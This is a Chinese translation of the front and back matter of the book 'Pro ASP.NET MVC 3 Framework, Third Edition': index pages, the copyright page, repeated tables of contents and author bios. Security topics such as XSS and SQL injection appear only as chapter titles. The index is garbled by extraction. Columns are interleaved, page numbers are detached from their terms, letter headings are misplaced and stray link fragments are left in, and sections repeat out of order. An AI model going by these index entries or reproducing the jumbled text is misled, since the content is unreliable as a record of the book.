
`ViewData.ModelMetadata.IsNullableValueType` 属性，567

`ValidationAntiForgeryToken` 筛选器，455

`ValidationAttribute` 类，618, 638

`ViewData.TemplateInfo` 属性，568–569

`ValidationContext` 参数，`Validate` 方法，621

`ViewData.TemplateInfo.FormattedModelValue` 属性，568

`ValidationMessageFor` 帮助器方法，610

`ValidationResult` 对象，622

# 索引

`ViewEngine.Engines`集合, 497
`ViewEngineResult`类, 494–497
`Views/Shared`文件夹, 122, 253, 307, 310
`ViewEngines.Engines`集合, 497–498, 505
`Views/Shared/_Layout.cshtml`文件, 202
`ViewLocationFormats`属性, 504–505
`Views/Shared/Error.cshtml`视图, 450](#index_split_006.html#p446)
`ViewName`属性, 401](#index_split_005.html#p397)
`Views/Shared/ProductSummary.cshtml`, 192, 217,
`ViewResult`类, 37, 40, 398–399, 401–402, 493–494,
298
498, 540
`ViewStart.cshtml`文件, 122, 124, 310
`ViewResult`请求, 498](#index_split_007.html#p492)
`VIEWSTATE`字段, 57](#index_split_000.html#p59)
`ViewResult.ViewData.Model`属性, 405
`Views/Web.config`文件, 181, 306–307
视图, 37–42, 113–114, 165–167, 285–289, 493–541
虚拟目录, 779–780
向 Razor 视图添加动态内容, 505–506,
`VirtualPathData`类, 372–373
512
可见性，通过模型元数据控制, 550–553
添加动态输出到, 41–42
安装 Visual C#功能, 19
子操作, 539–541
jQuery 库中的视觉效果, 699–701
创建新的, 37–40
Visual Studio。*另请参阅* Microsoft Visual Studio
自定义视图引擎, 493–499
调试器
`IView`类, 495–496
导致中断, 312–317
`IViewEngine`实现, 496–497
概述, 311–312
注册, 497–499
在 Visual Studio 中开发应用程序, 310](#index_split_004.html#p308)
编辑, 261–266
安装, 17–19
为表单渲染不同的, 52–54
MVC 框架项目，包含的 jQuery 文件,
HTML 辅助方法, 512–531
676
内置的, 516–531
Microsoft Visual Studio IDE。*请参阅* Microsoft Visual
外部的, 514–516
Studio IDE
内联，513–514
Visual Studio 向导，11
将命名空间导入，507–508
Visual Web Developer 功能，安装，19
MVC 约定，309–310
`vsdoc` 文件，690
分部，191–194, 205–207, 536–539
漏洞，XSS，715–716
将数据从操作方法传递到，403–408
提供视图模型对象，404–405
View Bag 功能，406–407
# W
View Data 功能，407–408
Razor 引擎，500–505
WAT（网站管理工具），管理
配置视图搜索位置，503–505
使用成员资格提供程序，743
Razor 视图，500–503
WatiN 工具，87
在 Razor 视图引擎中，基本视图，114–124
Web Accelerator，Google，382
通过渲染返回 HTML，399–403
Web 应用程序模板，647
节，532–535
Web Deploy 选项，发布 Web 对话框，791
可选渲染，535
Web 部署功能，在 IIS Express 中设置，
测试，535
26–29
URL 中的
Web 部署工具 2.0 - 安装，25–26
从路由数据生成，366
Web Deployment Tool 选项，WebPI，25
在链接中生成完全限定的 URL，365
Web Developer Express，18
生成 URL（而非链接）, 365
Web Developer Toolbar, 714
传递额外值，362–364
Web 开发
指定 HTML 属性，364
使用的敏捷方法，7–8
定位控制器，361–362
ASP.NET Web Forms，5–6
Views 文件夹，38, 375
历史, 3–6
Views/_ViewStart.cshtml 文件，310
Node.js，9
Views/Admin 文件夹，262
和 REST，7
Views/Admin/Edit.cshtml 文件，292
Ruby on Rails，8
Views/Cart/Index.cshtml 文件，228, 234
Sinatra，8
Views/Derived 文件夹，388
和 Web 标准，7
Views/Example/Index.aspx, 401
Web Forms，493, 507–508
Views/Home 文件夹，39, 340
Web 平台安装程序 (WebPI)，19–21, 25–26

# 索引

- `Views/产品文件夹, 114`
- `Web 部分, 318`
- `Views/Product/List.cshtml 视图, 310`
- `Web 服务器 (IIS)` 框，添加角色向导，24
- `Views/Products/List.cshtml, 193`

## W

- `Web 服务器 (IIS)` 角色设置，`服务器管理器`工具，
- `工作线程池`, 480–481, 486
- `工作线程`, 480–481, 484, 486
- `Web 服务器`角色，启用，23–24
- `WorkingWithAreas, 374`
- `网站管理工具 (WAT)`，管理
- `WorkingWithAreas.Areas.Admin.Controllers`, 379
- `成员资格提供程序`使用，743
- `工作站`，安装, 17–22
- `网站`, 779–781
- `基本软件, 19–21`
- `Web 标准`, 7
- `可选组件`, 21–22
- `Web.config` 文件
- `Visual Studio 2010`, 17–19
- `向其中添加命名空间`, 508–509
- `WPF (Windows Presentation Foundation), 69`
- `其中的编译设置, 762`
- `Write 方法, 502`
- `启用无 Cookie 的身份验证, 738`
- `WriteLiteral 方法, 502`
- `在其中启用表单身份验证, 735, 737`
- `启用 Windows 身份验证, 731`
- `用于管理成员资格`, 744–745

## X

- `施乐帕克研究中心 (Palo Alto Research Center), 63`
- `成员资格提供程序配置, 740`
- `准备转换`, 764–776
- `配置元素`, 768–771
- `X-HTTP-Method-Override, 477, 479`
- `替换元素, 772–773`
- `XML (可扩展标记语言)` 数据，返回，
- `设置和移除属性`, 771–772
- `416`
- `转换结构, 766–767`
- `XPath 表达式`, 775
- `使用 Locator 属性`, 773–776
- `XPath 模式`, `Locator 属性`模式, 774–775
- `在其中注册自定义成员资格提供程序, 748`
- `XPath 表示法, 769`
- `在其中注册自定义配置文件提供程序, 757`
- `XPath 运算符, 774`
- `在其中注册自定义角色提供程序`, 752
- `XSS (跨站脚本攻击), 711`
- `在其中设置 SqlProfileProvider, 753`
- `攻击`, 509–511
- `在其中设置 SqlRoleProvider`, 749
- `和 HTML 注入`, 715–722
- `设置以使用 IP 地址和域名`
- `JavaScript 语言字符串编码和 XSS`,
- `限制`, 759
- `720–722`
- `在其中存储凭据, 738–739`

# Pro ASP.NET MVC 3 Framework 专业版

## 第三版

### ■ ■ ■

亚当·弗里曼（ADAM FREEMAN）

史蒂文·桑德森（STEVEN SANDERSON）

Pro ASP.NET MVC 3 Framework, Third Edition 专业版

版权所有 © 2011 亚当·弗里曼和史蒂文·桑德森

保留所有权利。未经版权所有者及出版人事先书面许可，不得以任何形式或通过任何方式（电子或机械，包括影印、录制或任何信息存储检索系统）复制或传播本作品的任何部分。

ISBN-13（平装本）：978-1-4302-3404-3

ISBN-13（电子版）：978-1-4302-3405-0

本书中可能出现商标名称、标识和图像。对于每个出现的商标名称、标识或图像，我们并非每次都使用商标符号，而是仅以编辑方式使用这些名称、标识和图像，以维护商标所有者的利益，无意侵犯商标权。

本出版物中使用的商品名称、商标、服务标志及类似术语，即使未明确标识，也不应被视为对其是否受专有权利保护的看法表达。

总裁兼出版人：保罗·曼宁（Paul Manning）

首席编辑：尤安·白金汉（Ewan Buckingham）

技术审校：法比奥·克劳迪奥·费拉基亚蒂（Fabio Claudio Ferracchiati）

编辑委员会：史蒂夫·安格林（Steve Anglin）、马克·贝克纳（Mark Beckner）、尤安·白金汉（Ewan Buckingham）、加里·康奈尔（Gary Cornell）、乔纳森·根尼克（Jonathan Gennick）、乔纳森·哈塞尔（Jonathan Hassell）、米歇尔·洛曼（Michelle Lowman）、詹姆斯·马卡姆（James Markham）、马修·穆迪（Matthew Moodie）、杰夫·奥尔森（Jeff Olson）、杰弗里·佩珀（Jeffrey Pepper）、弗兰克·波尔曼（Frank Pohlmann）、道格拉斯·庞迪克（Douglas Pundick）、本·雷诺-克拉克（Ben Renow-Clarke）、多米尼克·沙克沙夫特（Dominic Shakeshaft）、马特·韦德（Matt Wade）、汤姆·韦尔什（Tom Welsh）

协调编辑：詹妮弗·L·布莱克威尔（Jennifer L. Blackwell）和玛丽·托宾（Mary Tobin）

文字编辑：莎伦·特德曼（Sharon Terdeman）、玛丽莲·史密斯（Marilyn Smith）和金·温普塞特（Kim Wimpsett）

排版：金·伯顿-韦斯曼（Kim Burton-Weisman）

索引编制：BIM 索引与校对服务

---

# 索引

### R

- Razor HTML 编码，716–717
- 请求验证，717–720

### W

- `Web.config` 表单，282
- 漏洞，715–716
- `Web.Debug.config` 文件，764
- XSS 速查表，717
- `WebGrid` 辅助器，524–529
- `WebImage` 辅助器，531
- `WebMail` 方法，59–60，531

### Y

- `WebMail.Send` 方法，60
- WebPI（Web 平台安装程序），19–21，25–26
- `yield` 关键字，97
- `Web.Release.config` 文件，764–765
- `WebRequest` 对象，490
- `WebRequest.BeginGetResponse` 方法，490
- `WebResponse` 对象，490

### Z

- `WebViewPage` 类，501–502
- 斑马条纹效果，691，707
- 欢迎页面，IIS 7.5，24
- 韦尔曼，丹（Wellman, Dan），701
- `WhenClassHas<T>()` 方法，136
- `WhenInjectedInto<T>()` 方法，136
- `When(predicate)` 方法，136
- `Where` 扩展方法，107
- `WillAttend` 属性，44，55
- Windows 身份验证，与 ASP.NET 平台，731
- Windows 身份验证模式，732
- Windows 客户端版本，限制，23
- Windows 窗体，68
- Windows 演示基础（WPF），69
- Windows Server 2008 R2，23
- `WithConstructorArgument` 方法，133，241
- `WithPropertyValue` 方法，132

艺术家：April Milne

封面设计：Anna Ishchenko

本书通过 Springer Science+Business Media, LLC. 在全球图书贸易中发行，地址：233 Spring Street, 6th Floor, New York, NY 10013。电话：1-800-SPRINGER，传真：(201) 348-4505，电子邮件：`orders-ny@springer-sbm.com`，或访问 `www.springeronline.com`。

如需了解翻译信息，请发送电子邮件至 `rights@apress.com`，或访问 `www.apress.com`。

Apress 及 friends of ED 的书籍可批量购买用于学术、企业或推广用途。大多数图书也提供电子书版本和许可证。如需更多信息，请参考我们的特殊批量销售–电子书许可网页：`www.apress.com/bulk-sales`。

本书中的信息按“原样”分发，不提供任何担保。尽管在编写本书时已采取一切预防措施，但作者和 Apress 均不对任何因使用本书信息而直接或间接导致的损失或损害承担任何责任。

本书的源代码可供读者在 `www.apress.com` 获取。

ii

*谨以此书献给我亲爱的妻子 Jacqui Griffyth，以及我的父亲 Tony Freeman。*
*——Adam*

**献给我的妻子 Zoe，她一如既往地爱我和支持我，也献给我们未来的孩子。**
*——Steven*

## 目录

**关于作者**................................................................................................... xxiii

**关于技术审校**................................................................................ xxiv

**致谢**................................................................................................... xxv

**第 1 部分：ASP.NET MVC 3 简介**............................................................................. 1

**第 1 章：核心理念是什么？** .................................................................................. 3

Web 开发简史.................................................................................. 3

传统 ASP.NET Web Forms............................................................................................................... 5

ASP.NET Web Forms 有何问题？................................................................................................ 6

当今的 Web 开发................................................................................................... 7

Web 标准与 REST ......................................................................................................................... 7

敏捷与测试驱动开发......................................................................................................... 7

Ruby on Rails............................................................................................................................................ 8

Sinatra ...................................................................................................................................................... 8

Node.js...................................................................................................................................................... 9

ASP.NET MVC 的主要优势............................................................................................ 9

MVC 架构.................................................................................................................................... 10

可扩展性............................................................................................................................................ 10

对 HTML 和 HTTP 的严格控制......................................................................................................... 11

可测试性............................................................................................................................................... 11

强大的路由系统....................................................................................................................... 11

基于 ASP.NET 平台的最佳部分构建.................................................................................... 12

现代化 API............................................................................................................................................. 12

ASP.NET MVC 是开源的................................................................................................................ 13

vi

■ 目录

谁应该使用 ASP.NET MVC？...................................................................................... 13

与 ASP.NET Web Forms 的比较................................................................................................. 13

从 Web Forms 迁移到 MVC........................................................................................................ 14

与 Ruby on Rails 的比较............................................................................................................ 14

与 MonoRail 的比较................................................................................................................... 14

ASP.NET MVC 3 的新特性........................................................................................ 15

本章小结......................................................................................................................... 15

**第 2 章：准备工作**....................................................................................... 17

准备工作站............................................................................................... 17

安装 Visual Studio 2010.................................................................................................................. 17

安装必备软件............................................................................................................ 19

安装可选组件.............................................................................................................. 21

准备服务器........................................................................................................ 22

启用 Web 服务器角色................................................................................................................ 23

安装附加组件........................................................................................................... 25

### 设置 Web 部署

获取更多信息

总结

## 第 3 章：你的第一个 MVC 应用程序

创建新的 ASP.NET MVC 项目

添加第一个控制器

理解路由

渲染网页

创建并渲染视图

添加动态输出

创建简单的数据输入应用程序

场景设置

设计数据模型

链接操作方法

构建表单

处理表单

添加验证

完成示例

总结

## 第 4 章：MVC 模式

MVC 的历史

理解 MVC 模式

理解领域模型

ASP.NET 对 MVC 的实现

# 比较 MVC 与其他模式

理解智能 UI 模式

应用领域驱动开发

建模示例领域

通用语言

聚合与简化

定义仓储

构建松耦合组件

使用依赖注入

一个 MVC 特定的依赖注入示例

使用依赖注入容器

自动化测试入门

理解单元测试

理解集成测试

总结

## 第 5 章：必备语言特性

C# 核心特性

使用自动实现的属性

使用对象和集合初始化器

使用扩展方法

使用 Lambda 表达式

使用自动类型推断

使用匿名类型

执行语言集成查询

理解 Razor 语法

创建项目

检查基本 Razor 视图

总结

## 第 6 章：MVC 必备工具

使用 Ninject

创建项目

Ninject 入门

创建依赖链

指定属性和参数值

使用自绑定

绑定到派生类型

使用条件绑定

将 Ninject 应用于 ASP.NET MVC

使用 Visual Studio 进行单元测试

创建项目

创建单元测试

运行单元测试（并失败）

实现功能

使用 Moq

将 Moq 添加到 Visual Studio 项目

使用 Moq 创建模拟对象

使用 Moq 进行单元测试

### 使用 Moq 进行验证

# 摘要

## 第 7 章：SportsStore：一个真实的应用程序

### 开始

创建 Visual Studio 解决方案和项目

添加引用

设置依赖注入容器

启动应用程序

### 启动领域模型

创建抽象仓库

创建模拟仓库

### 显示产品列表

添加控制器

添加视图

设置默认路由

运行应用程序

### 准备数据库

创建数据库

定义数据库架构

向数据库添加数据

创建 Entity Framework 上下文

创建产品仓库

### 添加分页功能

显示页面链接

优化 URL

### 设置样式

在布局中定义通用内容

添加 CSS 规则

创建分部视图

### 总结

## 第 8 章：SportsStore：导航与购物车

### 添加导航控件

筛选产品列表

优化 URL 方案

构建类别导航菜单

修正页码

### 构建购物车

定义购物车实体

添加“加入购物车”按钮

实现购物车控制器

显示购物车内容

### 使用模型绑定

创建自定义模型绑定器

### 完成购物车

从购物车中移除商品

添加购物车摘要

### 提交订单

### 扩展领域模型

### 添加结账流程

### 实现订单处理器

### 注册实现

### 完成购物车控制器

### 显示验证错误

### 显示摘要页面

### 总结

## 第 9 章：SportsStore：管理功能

### 添加目录管理

### 创建 CRUD 控制器

#### 在仓库中渲染产品网格

### 创建新布局

### 实现列表视图

### 编辑产品

### 创建新产品

### 删除产品

### 保护管理功能

### 设置表单身份验证

### 使用过滤器应用授权

### 创建身份验证提供程序

#### 创建账户控制器

### 创建视图

### 图片上传

### 扩展数据库

### 增强领域模型

### 更新实体框架概念模型

### 创建上传用户界面元素

#### 将图片保存到数据库

#### 实现`GetImage`操作方法

#### 显示产品图片

### 总结

# 第二部分：ASP.NET MVC 3 详解

## 第 10 章：MVC 项目概述

### 使用 Visual Studio MVC 项目

### 使用 Internet 和 Intranet 应用程序控制器

### 理解 MVC 约定

### 调试 MVC 应用程序

### 创建项目

### 启动 Visual Studio 调试器

### 使 Visual Studio 调试器中断

#### 使用编辑并继续功能

### 项目级依赖注入

### 总结

## 第 11 章：URL、路由和区域

### 路由系统介绍

# 创建路由项目................................................................................................................................ 326

# 介绍 URL 模式................................................................................................................................ 327

# 创建并注册简单路由........................................................................................................................ 329

# 定义默认值................................................................................................................................... 334

# 使用静态 URL 段........................................................................................................................... 336

# 定义自定义段变量........................................................................................................................ 340

# 定义可选 URL 段........................................................................................................................... 342

# 定义可变长度路由........................................................................................................................ 344

# 通过命名空间优先选择控制器........................................................................................................ 346

# 约束路由...................................................................................................................................... 349

# 路由磁盘文件请求........................................................................................................................ 354

# 绕过路由系统................................................................................................................................ 357

# 生成传出 URL............................................................................................................................... 358

## 准备项目...................................................................................................................................... 358

## 在视图中生成传出 URL................................................................................................................ 359

## 在操作方法中生成传出 URL......................................................................................................... 366

## 从特定路由生成 URL................................................................................................................... 367

# 自定义路由系统........................................................................................................................... 368

## 创建自定义 RouteBase 实现........................................................................................................ 368

## 创建自定义路由处理程序............................................................................................................ 373

# 使用区域...................................................................................................................................... 374

## 创建区域...................................................................................................................................... 375

## 填充区域...................................................................................................................................... 377

## 解决控制器歧义问题.................................................................................................................... 379

## 生成指向区域中操作的链接......................................................................................................... 380

# URL 架构最佳实践....................................................................................................................... 381

## 让 URL 简洁且人性化................................................................................................................... 381

## GET 与 POST：选择正确的方法................................................................................................... 382

# 总结............................................................................................................................................. 383

# **第 12 章：控制器与操作................................................................................................ 385**

## 控制器介绍.................................................................................................................................. 385

### 准备项目...................................................................................................................................... 385

### 使用 IController 创建控制器......................................................................................................... 385

### 通过派生 Controller 类创建控制器............................................................................................... 387

## 接收输入...................................................................................................................................... 389

### 从上下文对象获取数据................................................................................................................ 389

### 使用操作方法参数........................................................................................................................ 391

## 生成输出...................................................................................................................................... 393

### 理解操作结果............................................................................................................................... 395

### 通过渲染视图返回 HTML............................................................................................................. 399

### 将数据从操作方法传递到视图..................................................................................................... 403

### 执行重定向.................................................................................................................................. 409

### 返回文本数据............................................................................................................................... 414

### 返回 XML 数据............................................................................................................................... 416

### 返回 JSON 数据............................................................................................................................. 417

### 返回文件和二进制数据................................................................................................................ 418

# 返回错误与 HTTP 状态码

创建自定义操作结果

总结

## 第 13 章：筛选器

使用筛选器

介绍四种基本筛选器类型

将筛选器应用于控制器和操作方法

使用授权筛选器

使用异常筛选器

使用操作和结果筛选器

使用其他筛选器功能

使用内置筛选器

总结

## 第 14 章：控制器扩展性

请求处理管道组件

创建控制器工厂

定义自定义控制器工厂

注册自定义控制器工厂

使用内置控制器工厂

命名空间优先级排序

自定义`DefaultControllerFactory`的控制器创建

创建自定义操作调用器

使用内置操作调用器

使用自定义操作名称

使用操作方法选择

使用操作方法选择器支持 REST 服务

通过专用控制器提升性能

使用无会话控制器

使用异步控制器

总结

## 第 15 章：视图

创建自定义视图引擎

创建自定义`IView`

实现`IViewEngine`

注册自定义视图引擎

使用 Razor 引擎

理解 Razor 视图渲染

向 Razor 视图添加依赖注入

配置视图搜索位置

向 Razor 视图添加动态内容

使用内联代码

使用 HTML 帮助器

创建内联 HTML 帮助器

创建外部帮助器方法

使用内置 HTML 帮助器

使用节

测试节是否存在

渲染可选节

### 使用分部视图
创建分部视图
使用强类型分部视图
使用子操作
创建子操作
渲染子操作
总结

## 第 16 章：模型模板
使用模板化视图辅助方法
为生成的 HTML 设置样式
使用模型元数据
处理复杂类型参数
自定义模板化视图辅助方法系统
创建自定义编辑器模板
创建自定义显示模板
创建通用模板
替换内置模板
使用`ViewData.TemplateInfo`属性
向模板传递附加元数据
理解元数据提供程序系统
创建自定义模型元数据提供程序
自定义数据注解模型元数据提供程序
总结

## 第 17 章：模型绑定
理解模型绑定
使用默认模型绑定器
绑定到简单类型
绑定到复杂类型
绑定到数组和集合
手动调用模型绑定
将绑定限制到特定数据源
处理绑定错误
使用模型绑定接收文件上传
自定义模型绑定系统
创建自定义值提供程序
创建依赖感知模型绑定器
创建自定义模型绑定器
创建模型绑定器提供程序
使用`ModelBinder`特性
总结

## 第 18 章：模型验证
创建项目
显式验证模型
显示验证消息
显示属性级验证消息
使用替代验证技术
在模型绑定器中执行验证
使用元数据指定验证规则
总结

### 定义自验证模型
### 创建自定义验证提供程序
### 执行客户端验证
### 启用和禁用客户端验证
### 使用客户端验证
### 理解客户端验证的工作原理
### 自定义客户端验证
### 执行远程验证
### 总结

## 第 19 章：非侵入式 Ajax

### 使用 MVC 非侵入式 Ajax
### 创建项目
### 启用和禁用非侵入式 Ajax
### 使用非侵入式 Ajax 表单
### 理解非侵入式 Ajax 的工作原理
### 设置 Ajax 选项
### 确保优雅降级
### 在发起 Ajax 请求时向用户提供反馈
### 在发起请求前提示用户
### 创建 Ajax 链接
### 确保链接的优雅降级
### 使用 Ajax 回调
### 使用 JSON
### 为控制器添加 JSON 支持
### 在浏览器中处理 JSON
### 在操作方法中检测 Ajax 请求
### 接收 JSON 数据
### 总结

## 第 20 章：jQuery

### 创建项目
### 引用 jQuery
### 编写 jQuery 代码
### 创建 jQuery 沙箱
### jQuery 基础理论
### 理解 jQuery 选择器
### 使用 jQuery 过滤器
### 理解 jQuery 方法
### 等待 DOM 加载
### 使用 jQuery CSS 方法
### 操作 DOM
### 使用 jQuery 事件
### 使用 jQuery 视觉效果
### 使用 jQuery UI
### 引用 jQuery UI
### 制作更美观的按钮
### 使用滑块
### 总结

# 第三部分：成功交付 ASP.NET MVC 3 项目

## 第 21 章：安全与漏洞

所有输入均可被伪造

伪造 HTTP 请求

跨站脚本攻击与 HTML 注入

理解 XSS 漏洞

Razor HTML 编码

请求验证

JavaScript 字符串编码与 XSS

会话劫持

通过客户端 IP 地址检查进行防御

通过在 Cookie 上设置 `HttpOnly` 标志进行防御

跨站请求伪造

攻击

防御

使用防伪造辅助器防止 CSRF

SQL 注入

攻击

使用参数化查询进行防御

使用对象关系映射进行防御

安全使用 MVC 框架

不要意外暴露操作方法

不允许模型绑定更改敏感属性

总结

## 第 22 章：身份验证与授权

使用 Windows 身份验证  
使用表单身份验证  
设置表单身份验证  
使用无 Cookie 表单身份验证  
使用成员资格、角色和配置文件  
设置并使用成员资格  
设置并使用角色  
设置并使用配置文件  
为何不应使用基于 URL 的授权  
使用 IP 地址和域限制访问  
本章小结

## 第 23 章：部署

为部署准备应用程序  
在部署前检测视图错误  
配置动态页面编译  
准备 Bin 部署  
准备用于转换的 `Web.config` 文件  
准备用于数据库部署的项目  
理解 IIS 基础知识  
理解网站  
理解虚拟目录  
理解应用程序池  
将网站绑定到主机名、IP 地址和端口  
为部署准备服务器  
部署应用程序  
通过复制文件部署应用程序  
使用部署包  
使用一键发布  
本章小结

# 索引

## 关于作者

**亚当·弗里曼** 是一位经验丰富的 IT 专业人士，曾在多家公司担任高级职务，最近在一家全球银行担任首席技术官和首席运营官。现已退休，他将时间用于写作和备战他的首次铁人三项比赛。这是他关于编程的第十一本书，也是关于 .NET 的第九本。

**史蒂文·桑德森** 在微软担任 Web 平台与工具团队的项目经理，致力于确保微软的 Web 技术对开发者尽可能有用。他曾在跨国公司和初创企业中体验过 Web 开发者的生活，并经常就这一主题撰写文章和发表演讲。在工作之余，他在 `http://github.com/SteveSanderson` 上开发和维护开源项目。

## 关于技术审校

**法比奥·克劳迪奥·费拉基亚蒂** 是一位使用微软技术的高级顾问和高级分析师/开发者。他就职于 Brain Force（`www.brainforce.com`）的意大利分公司（`www.brainforce.it`）。

法比奥是微软认证的 .NET 解决方案开发专家、微软认证的 .NET 应用程序开发专家、微软认证专家，同时也是一位多产的作者和技术审校。在过去十年中，他为意大利和国际杂志撰写文章，并合著了十多本涵盖各种计算机主题的书籍。

## 致谢

我们要感谢 Apress 的每一位成员为本书出版所付出的辛勤努力。特别感谢 **詹妮弗·布莱克威尔** 让我们保持正轨，以及 **尤安·白金汉** 委托并编辑了本次修订版。我们还要感谢技术审校 **法比奥·克劳迪奥·费拉基亚蒂**，他的努力使本书比原本更加出色。

——亚当·弗里曼 和 史蒂夫·桑德森

# 封面

- 内容速览
- 目录
- 关于作者
- 关于技术审校
- 致谢

# 第一部分 — ASP.NET MVC 3 简介

## 第 1 章：核心理念是什么？

### Web 开发简史

- 传统 ASP.NET Web Forms
- ASP.NET Web Forms 有何不足？

### 当今 Web 开发

- Web 标准与 REST
- 敏捷与测试驱动开发
- Ruby on Rails
- Sinatra
- Node.js

### ASP.NET MVC 的主要优势

- MVC 架构
- 可扩展性
- 对 HTML 和 HTTP 的严格控制
- 可测试性
- 强大的路由系统
- 基于 ASP.NET 平台的最佳部分构建
- 现代化 API
- ASP.NET MVC 是开源的

### 谁应该使用 ASP.NET MVC？

- 与 ASP.NET Web Forms 的对比
- 从 Web Forms 迁移到 MVC
- 与 Ruby on Rails 的对比
- 与 MonoRail 的对比

### ASP.NET MVC 3 的新特性

### 本章小结

## 第 2 章：准备工作

### 准备工作站

- 安装 Visual Studio 2010
- 安装必备软件
- 安装可选组件

### 准备服务器

- 启用 Web 服务器角色
- 安装附加组件
- 设置 Web 部署

### 获取更多信息

### 本章小结

## 第 3 章：你的第一个 MVC 应用程序

### 创建新的 ASP.NET MVC 项目

- 添加第一个控制器
- 理解路由

### 渲染网页

- 创建并渲染视图
- 添加动态输出

### 创建简单的数据输入应用程序

- 场景设定
- 设计数据模型
- 链接操作方法
- 构建表单
- 处理表单
- 添加验证
- 完成示例

### 本章小结

## 第 4 章：MVC 模式

### MVC 的历史

### 理解 MVC 模式

### 理解领域模型

- ASP.NET 对 MVC 的实现
- 将 MVC 与其他模式进行比较
- 理解智能 UI 模式

### 应用领域驱动开发

- 建模示例领域
- 通用语言
- 聚合与简化
- 定义仓储

### 构建松耦合组件

- 使用依赖注入
- 一个 MVC 特定的依赖注入示例
- 使用依赖注入容器

### 自动化测试入门

- 理解单元测试
- 理解集成测试

### 本章小结

## 第 5 章：必备语言特性

### 必备 C# 特性

- 使用自动实现的属性
- 使用对象和集合初始化器
- 使用扩展方法
- 使用 Lambda 表达式
- 使用自动类型推断
- 使用匿名类型
- 执行语言集成查询

### 理解 Razor 语法

- 创建项目
- 检查基本 Razor 视图

### 本章小结

## 第 6 章：MVC 必备工具

### 使用 Ninject

- 创建项目
- Ninject 入门
- 创建依赖链
- 指定属性和参数值
- 使用自绑定
- 绑定到派生类型
- 使用条件绑定

### 将 Ninject 应用于 ASP.NET MVC

### 使用 Visual Studio 进行单元测试

- 创建项目
- 创建单元测试
- 运行单元测试（并失败）
- 实现功能

### 使用 Moq

- 将 Moq 添加到 Visual Studio 项目
- 使用 Moq 创建模拟对象
- 使用 Moq 进行单元测试
- 使用 Moq 进行验证

### 本章小结

## 第 7 章：SportsStore：一个真实应用程序

### 开始

- 创建 Visual Studio 解决方案和项目
- 添加引用
- 设置 DI 容器
- 启动应用程序

### 开始领域模型

### 创建抽象仓库

- 制作模拟仓库

### 显示产品列表

- 添加控制器
- 添加视图
- 设置默认路由
- 运行应用程序

### 准备数据库

- 创建数据库
- 定义数据库架构
- 向数据库添加数据
- 创建实体框架上下文
- 创建产品仓库

### 添加分页功能

- 显示页面链接
- 优化 URL

### 样式化内容

- 在布局中定义公共内容
- 添加 CSS 规则
- 创建分部视图

### 总结

## 第 8 章：SportsStore：导航与购物车

### 添加导航控件

- 筛选产品列表
- 优化 URL 方案
- 构建类别导航菜单
- 修正页面计数

### 构建购物车

- 定义购物车实体
- 添加“加入购物车”按钮
- 实现购物车控制器
- 显示购物车内容

### 使用模型绑定

- 创建自定义模型绑定器

### 完成购物车功能

- 从购物车中移除商品
- 添加购物车摘要

### 提交订单

- 扩展领域模型
- 添加结账流程
- 实现订单处理器
- 注册实现
- 完成购物车控制器
- 显示验证错误
- 显示摘要页面

### 总结

## 第 9 章：SportsStore：管理功能

### 添加目录管理

- 创建 CRUD 控制器
- 在仓库中渲染产品网格
- 创建新布局
- 实现列表视图
- 编辑产品
- 创建新产品
- 删除产品

### 保护管理功能

- 设置表单身份验证
- 使用过滤器应用授权
- 创建身份验证提供程序
- 创建账户控制器
- 创建视图

### 图片上传

- 扩展数据库
- 增强领域模型
- 更新实体框架概念模型
- 创建上传用户界面元素
- 将图片保存到数据库
- 实现 GetImage 操作方法
- 显示产品图片

### 总结

# --- 第二部分 --- ASP.NET MVC 3 详解

## 第 10 章：MVC 项目概述

### 使用 Visual Studio MVC 项目

- 使用 Internet 和 Intranet 应用程序控制器
- 理解 MVC 约定

### 调试 MVC 应用程序

- 创建项目
- 启动 Visual Studio 调试器
- 使 Visual Studio 调试器中断
- 使用编辑并继续功能

### 项目级依赖注入

### 总结

## 第 11 章：URL、路由和区域

## 路由系统介绍

- 创建路由项目
- 介绍 URL 模式
- 创建并注册简单路由
- 定义默认值
- 使用静态 URL 段
- 定义自定义段变量
- 定义可选 URL 段
- 定义可变长度路由
- 按命名空间优先选择控制器
- 约束路由
- 路由磁盘文件请求
- 绕过路由系统

### 生成出站 URL

- 准备项目
- 在视图中生成出站 URL
- 在操作方法中生成出站 URL
- 从特定路由生成 URL

### 自定义路由系统

- 创建自定义 RouteBase 实现
- 创建自定义路由处理程序

### 使用区域

- 创建区域
- 填充区域
- 解决控制器歧义问题
- 生成指向区域中操作的链接

### URL 架构最佳实践

- 使 URL 简洁且人性化
- GET 和 POST：选择正确的方法

### 总结

# 第 12 章：控制器和操作

## 控制器介绍

# 目录

- 准备项目
  - 使用 IController 创建控制器
  - 通过派生 Controller 类创建控制器
- 接收输入
  - 从上下文对象获取数据
  - 使用操作方法参数
- 生成输出
  - 理解操作结果
  - 通过渲染视图返回 HTML
  - 将数据从操作方法传递到视图
  - 执行重定向
  - 返回文本数据
  - 返回 XML 数据
  - 返回 JSON 数据
  - 返回文件和二进制数据
  - 返回错误和 HTTP 状态码
  - 创建自定义操作结果
- 总结
- 第 13 章：筛选器
  - 使用筛选器
    - 介绍四种基本筛选器类型
    - 将筛选器应用于控制器和操作方法
    - 使用授权筛选器
    - 使用异常筛选器
    - 使用操作和结果筛选器
    - 使用其他筛选器功能
    - 使用内置筛选器
  - 总结
- 第 14 章：控制器可扩展性
  - 请求处理管道组件
  - 创建控制器工厂
    - 定义自定义控制器工厂
    - 注册自定义控制器工厂
  - 使用内置控制器工厂
    - 命名空间优先级
    - 自定义 DefaultControllerFactory 的控制器创建
  - 创建自定义操作调用器
  - 使用内置操作调用器
    - 使用自定义操作名称
    - 使用操作方法选择
    - 使用操作方法选择器支持 REST 服务
  - 使用专用控制器提升性能
    - 使用无会话控制器
    - 使用异步控制器
  - 总结
- 第 15 章：视图
  - 创建自定义视图引擎
    - 创建自定义 IView
    - 创建 IViewEngine 实现
    - 注册自定义视图引擎
  - 使用 Razor 引擎
    - 理解 Razor 视图渲染
    - 向 Razor 视图添加依赖注入
    - 配置视图搜索位置
  - 向 Razor 视图添加动态内容
- 使用内联代码
  - 使用 HTML 辅助方法
    - 创建内联 HTML 辅助方法
    - 创建外部辅助方法
    - 使用内置 HTML 辅助方法
  - 使用节
    - 测试节是否存在
    - 渲染可选节
  - 使用分部视图
    - 创建分部视图
    - 使用强类型分部视图
  - 使用子操作
    - 创建子操作
    - 渲染子操作
  - 总结
- 第 16 章：模型模板
  - 使用模板化视图辅助方法
    - 样式化生成的 HTML
    - 使用模型元数据
    - 处理复杂类型参数
  - 自定义模板化视图辅助方法系统
